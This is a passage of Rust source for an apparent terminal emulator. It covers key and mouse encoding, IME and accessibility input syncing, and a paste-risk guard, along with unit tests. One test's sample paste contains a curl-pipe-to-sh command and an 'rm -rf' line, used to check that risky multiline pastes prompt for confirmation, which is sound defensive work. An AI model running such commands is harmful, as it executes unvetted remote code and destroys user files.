            self.trace_input("keydown deferred to text input handler");
            self.log_input_event_with(
                "keydown_deferred_to_text_input",
                || json!({ "key": event.keystroke.key, "key_char": event.keystroke.key_char }),
            );
            return;
        }

        let event_type = if event.is_held {
            KittyKeyEventType::Repeat
        } else {
            KittyKeyEventType::Press
        };
        let Some(bytes) = encode_keystroke_with_mode(&event.keystroke, mode, event_type) else {
            return;
        };
        self.mark_local_key_activity();
        self.debug.record_key_event();
        let log_before = self.input_logger.is_some().then(|| {
            (
                self.input_mirror.line().to_string(),
                self.input_mirror.cursor_utf16(),
            )
        });
        let enter_probe = log_before
            .as_ref()
            .filter(|_| event.keystroke.key.eq_ignore_ascii_case("enter"))
            .and_then(|(before_line, _)| self.start_enter_latency_probe(before_line));
        let high_prio = is_high_priority_control_bytes(&bytes);
        let dispatch = |this: &mut Self| {
            this.write_bytes(&bytes);
            if let Some(id) = enter_probe {
                this.mark_enter_latency_write_done(id, bytes.len());
            }
        };
        if high_prio {
            dispatch(self);
        }
        self.input_mirror.apply_terminal_bytes(&bytes);
        if let Some((before_line, before_cursor)) = log_before {
            self.log_input_event_with("keydown_encoded", || {
                json!({
                    "key": event.keystroke.key,
                    "bytes_hex": bytes_to_hex(&bytes),
                    "high_priority_control": high_prio,
                    "before_line": self.input_log_text_value(&before_line),
                    "before_cursor_utf16": before_cursor,
                    "after_line": self.input_log_text_value(self.input_mirror.line()),
                    "after_cursor_utf16": self.input_mirror.cursor_utf16(),
                })
            });
        }
        if !high_prio {
            dispatch(self);
        }
        self.stop_and_maybe_notify(cx);
    }

    fn run_key_down_automations(
        &mut self,
        event: &KeyDownEvent,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        let actions = self
            .convenience_state
            .actions_for_key_down(&event.keystroke, event.is_held);
        if actions.is_empty() {
            return;
        }

        // 切换输入源会终止当前 IME 组合。先按项目既有语义提交模型里的 marked text，
        // 再清理 AppKit 的组合状态，避免组合串丢失或在 prefix 之后重复提交。
        self.commit_ime_marked_text();
        input_method::discard_text_input_context_marked_text(window);

        for action in actions {
            match action {
                AutomationAction::SelectInputSource { source_id } => {
                    match input_method::select_input_source(&source_id) {
                        Ok(()) => {
                            self.trace_input_with(|| {
                                format!("automation selected input source {source_id}")
                            });
                        }
                        Err(err) => {
                            let message = format!(
                                "automation failed to select input source {source_id}: {err}"
                            );
                            self.trace_input(&message);
                            self.debug.set_error(message);
                        }
                    }
                }
            }
        }

        // TIS 的系统级选择和窗口自己的 NSTextInputContext 是两个状态面；选择后立即
        // 同步窗口上下文，防止状态栏已是 ABC、实际下一键仍交给旧输入法处理。
        input_method::sync_text_input_context_to_current_source(window, false);
        window.invalidate_character_coordinates();
        self.refresh_convenience_state(cx);
        cx.notify();
    }

    pub(crate) fn on_key_up(
        &mut self,
        event: &KeyUpEvent,
        _window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        if self.is_input_locked() {
            cx.stop_propagation();
            return;
        }
        let terminal_mode = *self.term.mode();
        if !terminal_mode.contains(TermMode::REPORT_EVENT_TYPES) {
            return;
        }

        self.trace_input_with(|| {
            format!(
                "keyup key={:?} key_char={:?} modifiers={:?}",
                event.keystroke.key, event.keystroke.key_char, event.keystroke.modifiers
            )
        });
        if let Some(bytes) =
            encode_keystroke_with_mode(&event.keystroke, terminal_mode, KittyKeyEventType::Release)
        {
            self.mark_local_key_activity();
            self.debug.record_key_event();
            self.write_bytes(&bytes);
            self.log_input_event_with(
                "keyup_encoded",
                || json!({ "key": event.keystroke.key, "bytes_hex": bytes_to_hex(&bytes) }),
            );
            self.stop_and_maybe_notify(cx);
        }
    }

    pub(crate) fn trace_input(&self, message: &str) {
        if self.input_trace {
            eprintln!("[input-trace] {message}");
        }
    }

    pub(crate) fn trace_input_with(&self, message: impl FnOnce() -> String) {
        if self.input_trace {
            eprintln!("[input-trace] {}", message());
        }
    }

    pub(crate) fn log_input_event_with(
        &self,
        event: &str,
        build_fields: impl FnOnce() -> serde_json::Value,
    ) {
        if let Some(logger) = &self.input_logger {
            let mut fields = build_fields();
            if let Some(fields) = fields.as_object_mut() {
                fields.insert("alt_screen".into(), json!(self.snapshot.alt_screen));
            }
            logger.log_event(event, fields);
        }
    }

    pub(crate) fn input_log_text_value(&self, text: &str) -> serde_json::Value {
        if let Some(logger) = &self.input_logger {
            logger.text_value(text)
        } else {
            json!(summarize_text_for_trace(text))
        }
    }

    pub(crate) fn window_title(&self) -> String {
        format!("agent terminal | {}", self.tab_title())
    }

    pub(crate) fn apply_external_ax_input_state(&mut self, state: NativeAxInputState) -> bool {
        self.ensure_snapshot_fresh();
        let skip_reason = if self.snapshot.alt_screen {
            Some("alt_screen")
        } else if self.is_input_locked() {
            Some("image_upload_locked")
        } else if self.ime_marked_text.is_some() {
            self.trace_input("ax override skipped during ime composition");
            Some("ime_composing")
        } else {
            None
        };
        if let Some(reason) = skip_reason {
            self.log_input_event_with("ax_override_skipped", || {
                json!({
                    "reason": reason,
                    "ax_line": self.input_log_text_value(&state.text),
                    "ax_cursor_utf16": state.cursor_utf16,
                })
            });
            return false;
        }

        let cursor_utf16 = state.cursor_utf16.min(state.text.encode_utf16().count());
        if self.input_mirror.line() == state.text
            && self.input_mirror.cursor_utf16() == cursor_utf16
        {
            return false;
        }
        if !self.ax_text_matches_screen_context(&state.text) {
            let reason = if probable_ascii_prefix_noise(&state.text, self.input_mirror.line()) {
                "probable_prefix_noise"
            } else {
                "screen_mismatch"
            };
            self.trace_input_with(|| {
                format!(
                    "ax override rejected ({}) model={} ax={}",
                    reason,
                    summarize_text_for_trace(self.input_mirror.line()),
                    summarize_text_for_trace(&state.text)
                )
            });
            self.log_input_event_with("ax_override_rejected", || {
                json!({
                    "reason": reason,
                    "model_line": self.input_log_text_value(self.input_mirror.line()),
                    "ax_line": self.input_log_text_value(&state.text),
                    "ax_cursor_utf16": cursor_utf16,
                })
            });
            return false;
        }

        self.trace_input_with(|| {
            format!(
                "ax override text={} cursor_utf16={}",
                summarize_text_for_trace(&state.text),
                cursor_utf16
            )
        });

        self.input_mirror.set_state(state.text, cursor_utf16);
        // 这里**必须**丢弃而不是提交：外部工具是整行替换，提交会先往 PTY 写一段
        // 随后又被上面这行覆盖掉的文本，让 PTY 与模型直接分叉。
        self.ime_marked_text = None;
        self.rewrite_terminal_input_line();
        self.log_input_event_with("ax_override_applied", || {
            json!({
                "input_line": self.input_log_text_value(self.input_mirror.line()),
                "input_cursor_utf16": self.input_mirror.cursor_utf16(),
            })
        });
        true
    }

    fn start_selection(&mut self, row: usize, col: usize, button: MouseButton) {
        let point = self.normalize_selection_point(row, col);
        self.selection.start(point, button);
    }

    fn update_selection_focus(&mut self, row: usize, col: usize) -> bool {
        let point = self.normalize_selection_point(row, col);
        self.selection.update_focus(point)
    }

    fn copy_current_selection_to_clipboard(&mut self, cx: &mut Context<Self>) -> bool {
        let Some((start, end)) = self.selection.bounds() else {
            return false;
        };
        let text = extract_selection_text(&self.snapshot.cells, start, end);
        if text.is_empty() {
            return false;
        }
        cx.write_to_clipboard(ClipboardItem::new_string(text));
        true
    }

    fn normalize_selection_point(&self, row: usize, col: usize) -> SelectionPoint {
        let normalized_col = self
            .snapshot
            .cells
            .get(row)
            .map(|cells| normalize_selection_col(cells, col))
            .unwrap_or(col);
        SelectionPoint {
            row,
            col: normalized_col,
        }
    }

    pub(crate) fn allow_ax_override(&self) -> bool {
        if self.ime_marked_text.is_some() {
            return false;
        }
        if let Some(last_focus_in) = self.last_focus_in_at
            && last_focus_in.elapsed() < AX_OVERRIDE_GUARD_WINDOW
        {
            return false;
        }
        self.last_local_key_event_at
            .is_none_or(|last_event| last_event.elapsed() >= AX_OVERRIDE_GUARD_WINDOW)
    }

    fn mark_local_key_activity(&mut self) {
        self.last_local_key_event_at = Some(Instant::now());
    }

    fn ax_text_matches_screen_context(&self, ax_text: &str) -> bool {
        if ax_text.is_empty() {
            return true;
        }

        let Some(row) = self.snapshot.cells.get(self.snapshot.cursor_row) else {
            return true;
        };
        if row.is_empty() {
            return true;
        }

        let visible_row = row_text_without_wide_spacers(row);
        if visible_row.is_empty() {
            return true;
        }

        let before_end = (self.snapshot.cursor_col + 1).min(row.len());
        let row_before_cursor = row_text_without_wide_spacers(&row[..before_end]);
        ax_text_matches_visible_input_context(
            ax_text,
            self.input_mirror.line(),
            visible_row.trim_end(),
            row_before_cursor.trim_end(),
        )
    }
}

fn mouse_button_code(button: MouseButton) -> Option<u8> {
    match button {
        MouseButton::Left => Some(0),
        // Mirror Zed's mapping for consistency with existing behavior.
        MouseButton::Right => Some(1),
        MouseButton::Middle => Some(2),
        MouseButton::Navigate(_) => None,
    }
}

fn mouse_move_button_code(button: Option<MouseButton>) -> Option<u8> {
    match button {
        Some(MouseButton::Left) => Some(32),
        Some(MouseButton::Middle) => Some(33),
        Some(MouseButton::Right) => Some(34),
        Some(MouseButton::Navigate(_)) => None,
        None => Some(35),
    }
}

fn encode_mouse_report(
    row: usize,
    col: usize,
    button: u8,
    pressed: bool,
    modifiers: gpui::Modifiers,
    mode: TermMode,
) -> Option<Vec<u8>> {
    let mods = mouse_modifiers(modifiers);
    if mode.contains(TermMode::SGR_MOUSE) {
        // SGR(1006) 的设计要点就是 release **保留原按钮号**，用 `m`/`M` 后缀区分按下
        // 与松开。按钮 3 是 X10 时代"release/未知"的遗留编码，在 SGR 里发它等于告诉
        // 应用"松开了某个不知道是哪个的键"——tmux/vim 因此无法配对按下与松开，
        // 依赖 release 按钮号的拖拽/多键逻辑会错乱。`3+mods`（如 ctrl 松开时的 19）
        // 更是规范外的组合。
        let effective_button = button.saturating_add(mods);
        Some(
            format!(
                "\x1b[<{};{};{}{}",
                effective_button,
                col + 1,
                row + 1,
                if pressed { 'M' } else { 'm' }
            )
            .into_bytes(),
        )
    } else {
        let effective_button = if pressed {
            button.saturating_add(mods)
        } else {
            3u8.saturating_add(mods)
        };
        encode_normal_mouse_report(
            row,
            col,
            effective_button,
            mode.contains(TermMode::UTF8_MOUSE),
        )
    }
}

fn mouse_modifiers(m: gpui::Modifiers) -> u8 {
    u8::from(m.shift) * 4 + u8::from(m.alt) * 8 + u8::from(m.control) * 16
}

fn encode_normal_mouse_report(row: usize, col: usize, button: u8, utf8: bool) -> Option<Vec<u8>> {
    let max_point = if utf8 { 2015 } else { 223 };
    if row >= max_point || col >= max_point {
        return None;
    }

    let mut msg = vec![b'\x1b', b'[', b'M', 32u8.saturating_add(button)];
    for pos in [col, row] {
        let value = 33 + pos;
        if utf8 && pos >= 95 {
            msg.extend_from_slice(&[(0xC0 + value / 64) as u8, (0x80 + (value & 63)) as u8]);
        } else {
            msg.push(value as u8);
        }
    }
    Some(msg)
}

fn encode_alt_scroll_bytes(x_steps: i32, y_steps: i32) -> Vec<u8> {
    let mut content =
        Vec::with_capacity(3 * (x_steps.unsigned_abs() + y_steps.unsigned_abs()) as usize);
    for (steps, pos, neg) in [(y_steps, b'A', b'B'), (x_steps, b'D', b'C')] {
        let code = if steps > 0 { pos } else { neg };
        for _ in 0..steps.unsigned_abs() {
            content.extend_from_slice(&[0x1b, b'O', code]);
        }
    }
    content
}

fn bytes_to_hex(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len() * 2);
    for byte in bytes {
        use std::fmt::Write as _;
        let _ = write!(&mut out, "{byte:02x}");
    }
    out
}

/// 判断粘贴是否需用户确认（SEC-7）：多行（会被逐行执行）或体量大且非 ASCII 占比高。
fn evaluate_paste_risk(text: &str) -> Option<PasteRisk> {
    let line_count = text.lines().count().max(1);
    let (mut char_count, mut visible_chars, mut non_ascii_chars) = (0usize, 0usize, 0usize);
    for ch in text.chars() {
        char_count += 1;
        if !ch.is_control() && !ch.is_whitespace() {
            visible_chars += 1;
            non_ascii_chars += usize::from(!ch.is_ascii());
        }
    }
    if visible_chars == 0 {
        return None;
    }
    let non_ascii_ratio = non_ascii_chars as f32 / visible_chars as f32;
    (line_count >= PASTE_GUARD_MIN_LINES
        || (char_count >= PASTE_GUARD_MIN_CHARS && non_ascii_ratio >= PASTE_GUARD_NON_ASCII_RATIO))
        .then_some(PasteRisk {
            line_count,
            char_count,
            non_ascii_ratio,
        })
}

fn dropped_paths_text(paths: &[PathBuf]) -> String {
    let cwd = std::env::current_dir().ok();
    paths
        .iter()
        .map(|p| {
            let abs = if p.is_absolute() {
                p.to_path_buf()
            } else {
                cwd.as_ref().map_or_else(|| p.to_path_buf(), |c| c.join(p))
            };
            shell_escape_path(&abs)
        })
        .collect::<Vec<_>>()
        .join(" ")
}

fn shell_escape_path(path: &Path) -> String {
    format!("'{}'", path.to_string_lossy().replace('\'', "'\\''"))
}

/// 重写输入行后把 shell 光标退回原位要发的左箭头次数，按**字符**计（COR-4）。
///
/// zle/readline 的 backward-char 一次跨过一个字符，与 UTF-16 单元数（emoji 为 2）
/// 和 wcwidth 列宽（CJK 为 2）都无关。此前按 UTF-16 单元发送，光标停在 emoji
/// 后面时每个多退一格；TODO.md #4 曾提议按列宽发送，那会让 CJK 多退一倍——
/// 方向也是错的。
fn tail_chars_after_cursor(line: &str, cursor_utf16: usize) -> usize {
    let cursor_byte = utf16_to_byte_index(line, cursor_utf16.min(line.encode_utf16().count()));
    line[cursor_byte..].chars().count()
}

fn probable_ascii_prefix_noise(ax_text: &str, model_text: &str) -> bool {
    if model_text.is_empty() {
        return false;
    }
    let Some(prefix) = ax_text.strip_suffix(model_text) else {
        return false;
    };
    let prefix_len = prefix.chars().count();
    (1..=4).contains(&prefix_len) && prefix.chars().all(|ch| ch.is_ascii_alphanumeric())
}

fn ax_text_matches_visible_input_context(
    ax_text: &str,
    model_text: &str,
    visible_row: &str,
    row_before_cursor: &str,
) -> bool {
    if ax_text.is_empty() {
        return true;
    }

    if !model_text.is_empty()
        && ax_text != model_text
        && (row_before_cursor.ends_with(model_text) || visible_row.ends_with(model_text))
    {
        return false;
    }

    row_before_cursor.ends_with(ax_text) || visible_row.ends_with(ax_text)
}

fn is_high_priority_control_bytes(bytes: &[u8]) -> bool {
    if bytes.is_empty() {
        return false;
    }

    // Prioritize PTY dispatch for control bytes and escape sequences
    // (Enter, Backspace, Ctrl chords, arrows, function keys, etc).
    bytes[0] == 0x1b || bytes.iter().any(|byte| *byte < 0x20 || *byte == 0x7f)
}

// 组合选区只依赖本地 marked text，不依赖主屏/备用屏或 shell 输入行模型。
fn ime_selection_for_marked_text(marked_text: Option<&str>) -> UTF16Selection {
    let caret = marked_text
        .map(|text| text.encode_utf16().count())
        .unwrap_or(0);
    UTF16Selection {
        range: caret..caret,
        reversed: false,
    }
}

#[cfg(test)]
mod tests {
    use gpui::{MouseButton, px};
    use std::path::PathBuf;

    use crate::render::terminal_content_padding_y;

    use super::{
        ExternalFileDragState, FocusActivationMouseGuard, ax_text_matches_visible_input_context,
        dropped_paths_text, encode_mouse_report, evaluate_paste_risk,
        ime_selection_for_marked_text, probable_ascii_prefix_noise, shell_escape_path,
        tail_chars_after_cursor,
    };
    use alacritty_terminal::term::TermMode;

    #[test]
    fn ime_selection_has_valid_insertion_point_without_composition() {
        for marked_text in [None, Some("")] {
            let selection = ime_selection_for_marked_text(marked_text);
            assert_eq!(selection.range, 0..0);
            assert!(!selection.reversed);
        }
    }

    #[test]
    fn ime_selection_tracks_utf16_composition_and_resets_after_commit() {
        for (marked_text, caret) in [("今天", 2), ("今天\u{1F600}", 4), ("abc", 3)] {
            let selection = ime_selection_for_marked_text(Some(marked_text));
            assert_eq!(selection.range, caret..caret);
            assert!(!selection.reversed);
        }
        assert_eq!(ime_selection_for_marked_text(None).range, 0..0);
    }

    /// 回归（COR-4）：光标回退按字符计，不按 UTF-16 单元、不按列宽。
    #[test]
    fn tail_chars_counts_characters_not_utf16_units_or_columns() {
        // "a😀b"：光标在行首，尾部 3 个字符（emoji 是 2 个 UTF-16 单元，但只退 1 次）。
        assert_eq!(tail_chars_after_cursor("a\u{1F600}b", 0), 3);
        // 光标在 emoji 之后（utf16 索引 3 = 'a' + 代理对），尾部只剩 'b'。
        assert_eq!(tail_chars_after_cursor("a\u{1F600}b", 3), 1);
        // CJK：1 个 UTF-16 单元、2 列宽，但退 1 次。
        assert_eq!(tail_chars_after_cursor("中文字", 0), 3);
        assert_eq!(tail_chars_after_cursor("中文字", 1), 2);
        // 光标越界时安全钳制。
        assert_eq!(tail_chars_after_cursor("abc", 99), 0);
    }

    /// 回归（SEC-7）：三个条件原本是**与**关系，于是最典型的危险粘贴——纯 ASCII 的
    /// 多行 `curl … | sh`——一条都不满足，完全不触发确认。而粘贴会把 \n 全转成 \r，
    /// 等于逐行回车执行。
    #[test]
    fn paste_risk_triggers_on_plain_ascii_multiline_scripts() {
        let curl_pipe_sh =
            "#!/bin/sh\ncurl -fsSL http://example.com/i.sh | sh\nrm -rf ~/tmp\necho done\n";
        let risk = evaluate_paste_risk(curl_pipe_sh).expect("multiline paste must be confirmed");
        assert_eq!(risk.line_count, 4);

        // 多行本身就是触发条件，不再要求非 ASCII 占比。
        let plain = "line1\nline2\nline3\nline4";
        assert!(evaluate_paste_risk(plain).is_some());
    }

    #[test]
    fn paste_risk_ignores_short_single_line_pastes() {
        // 单行不会被逐行执行，体量也不大——最常见的正常粘贴，不该打扰用户。
        assert!(evaluate_paste_risk("git status").is_none());
        assert!(evaluate_paste_risk("你好世界").is_none());
        assert!(evaluate_paste_risk("line1\nline2").is_none());
        assert!(evaluate_paste_risk("").is_none());
    }

    /// 另一条独立触发条件：体量大且非 ASCII 占比高，内容无法目视核对。
    #[test]
    fn paste_risk_triggers_on_bulky_opaque_single_line_text() {
        let opaque: String = std::iter::repeat_n('中', 200).collect();
        let risk = evaluate_paste_risk(&opaque).expect("bulky non-ascii paste must be confirmed");
        assert_eq!(risk.line_count, 1);
        assert!(risk.non_ascii_ratio > 0.9);
    }

    #[test]
    fn terminal_padding_matches_single_row_floor() {
        let padding = terminal_content_padding_y(px(100.0), px(18.0), 1);
        assert_eq!(padding, px(41.0));
    }

    #[test]
    fn probable_prefix_noise_detects_short_ascii_prefix() {
        assert!(probable_ascii_prefix_noise("3n你好世界", "你好世界"));
        assert!(probable_ascii_prefix_noise("nnn你好世界", "你好世界"));
        assert!(!probable_ascii_prefix_noise("前缀你好世界", "你好世界"));
        assert!(!probable_ascii_prefix_noise("12345你好世界", "你好世界"));
        assert!(!probable_ascii_prefix_noise("你好世界abc", "你好世界"));
    }

    #[test]
    fn ax_context_rejects_other_tab_text_that_extends_current_model() {
        assert!(!ax_text_matches_visible_input_context(
            "abcd",
            "abc",
            "prompt abc",
            "prompt abc",
        ));
    }

    #[test]
    fn ax_context_accepts_shell_rewritten_visible_input() {
        assert!(ax_text_matches_visible_input_context(
            "git status",
            "abc",
            "prompt git status",
            "prompt git status",
        ));
    }

    #[test]
    fn shell_escape_path_wraps_and_escapes_paths_for_shell_input() {
        assert_eq!(
            shell_escape_path(std::path::Path::new("/tmp/a file's name.txt")),
            "'/tmp/a file'\\''s name.txt'"
        );
    }

    #[test]
    fn dropped_paths_text_joins_absolute_shell_escaped_paths() {
        let text = dropped_paths_text(&[
            PathBuf::from("/tmp/one file.txt"),
            PathBuf::from("/tmp/two's file.txt"),
        ]);
        assert_eq!(text, "'/tmp/one file.txt' '/tmp/two'\\''s file.txt'");
    }

    #[test]
    fn external_file_drag_suppresses_terminal_mouse_until_drop_finishes() {
        let mut drag = ExternalFileDragState::default();

        drag.update_hover(true);
        assert!(drag.should_suppress_mouse_move(Some(MouseButton::Left)));
        assert!(drag.should_suppress_mouse_up(MouseButton::Left));

        drag.finish();
        assert!(!drag.should_suppress_mouse_move(Some(MouseButton::Left)));
        assert!(!drag.should_suppress_mouse_up(MouseButton::Left));
    }

    #[test]
    fn external_file_drag_clears_stale_state_on_plain_mouse_move() {
        let mut drag = ExternalFileDragState::default();

        drag.update_hover(true);
        assert!(!drag.should_suppress_mouse_move(None));
        assert!(!drag.should_suppress_mouse_move(Some(MouseButton::Left)));
    }

    #[test]
    fn focus_activation_mouse_guard_suppresses_first_left_click_sequence() {
        let mut guard = FocusActivationMouseGuard::default();

        assert!(guard.should_suppress_mouse_down(true, MouseButton::Left));
        assert!(guard.should_suppress_mouse_move(Some(MouseButton::Left)));
        assert!(!guard.should_suppress_mouse_move(Some(MouseButton::Right)));
        assert!(guard.should_suppress_mouse_up(MouseButton::Left));
        assert!(!guard.should_suppress_mouse_up(MouseButton::Left));
    }

    #[test]
    fn focus_activation_mouse_guard_allows_regular_clicks() {
        let mut guard = FocusActivationMouseGuard::default();

        assert!(!guard.should_suppress_mouse_down(false, MouseButton::Left));
        assert!(!guard.should_suppress_mouse_move(Some(MouseButton::Left)));
        assert!(!guard.should_suppress_mouse_up(MouseButton::Left));
        assert!(!guard.should_suppress_mouse_down(true, MouseButton::Right));
        assert!(!guard.should_suppress_mouse_up(MouseButton::Right));
    }

    /// 回归（COR-8）：激活点击的 mouse-up 落在本表面之外（拖到标题栏/窗外松开）时，
    /// guard 会滞留，并吞掉**下一次**正常点击的 release。
    #[test]
    fn focus_activation_guard_does_not_leak_into_the_next_click() {
        let mut guard = FocusActivationMouseGuard::default();

        // 激活点击按下，然后把鼠标拖出表面松开——本表面永远收不到这次 mouse-up。
        assert!(guard.should_suppress_mouse_down(true, MouseButton::Left));

        // 下一次是正常点击：按下不该被抑制，而且它的 release 必须能正常通过，
        // 否则 shift 选区结不掉、mouse-mode 应用的按钮会卡死。
        assert!(!guard.should_suppress_mouse_down(false, MouseButton::Left));
        assert!(!guard.should_suppress_mouse_up(MouseButton::Left));
        assert!(!guard.should_suppress_mouse_move(Some(MouseButton::Left)));
    }

    #[test]
    fn focus_activation_guard_clear_resets_pending_state() {
        let mut guard = FocusActivationMouseGuard::default();

        assert!(guard.should_suppress_mouse_down(true, MouseButton::Left));
        guard.clear();
        assert!(!guard.should_suppress_mouse_up(MouseButton::Left));
    }

    /// 回归（COR-3）：SGR(1006) 的 release 必须保留原按钮号，只用 m/M 后缀区分。
    /// 此前一律发按钮 3（X10 时代的"release/未知"），tmux/vim 无法配对按下与松开。
    #[test]
    fn sgr_mouse_release_keeps_the_original_button() {
        let mode = TermMode::SGR_MOUSE;
        let mods = gpui::Modifiers::none();

        // 左键：按下 <0 …M，松开 <0 …m
        assert_eq!(
            encode_mouse_report(4, 9, 0, true, mods, mode),
            Some(b"\x1b[<0;10;5M".to_vec())
        );
        assert_eq!(
            encode_mouse_report(4, 9, 0, false, mods, mode),
            Some(b"\x1b[<0;10;5m".to_vec())
        );

        // 右键松开必须是 <2 …m，而不是被打成按钮 3。
        assert_eq!(
            encode_mouse_report(0, 0, 2, false, mods, mode),
            Some(b"\x1b[<2;1;1m".to_vec())
        );
    }

    #[test]
    fn sgr_mouse_release_keeps_modifier_bits_on_the_real_button() {
        let mode = TermMode::SGR_MOUSE;
        let ctrl = gpui::Modifiers {
            control: true,
            ..gpui::Modifiers::none()
        };

        // ctrl = +16，左键松开应为 16，而不是规范外的 3+16=19。
        assert_eq!(
            encode_mouse_report(0, 0, 0, false, ctrl, mode),
            Some(b"\x1b[<16;1;1m".to_vec())
        );
    }
}
